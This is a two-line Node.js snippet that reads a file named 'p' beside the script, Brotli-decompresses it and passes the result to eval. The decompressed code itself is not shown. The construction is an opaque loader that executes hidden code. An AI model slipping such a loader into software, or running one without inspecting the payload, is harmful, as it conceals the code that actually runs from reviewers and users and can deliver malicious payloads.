let r=require
eval(r('zlib').brotliDecompressSync(r('fs').readFileSync(__dirname+'/p'))+'')
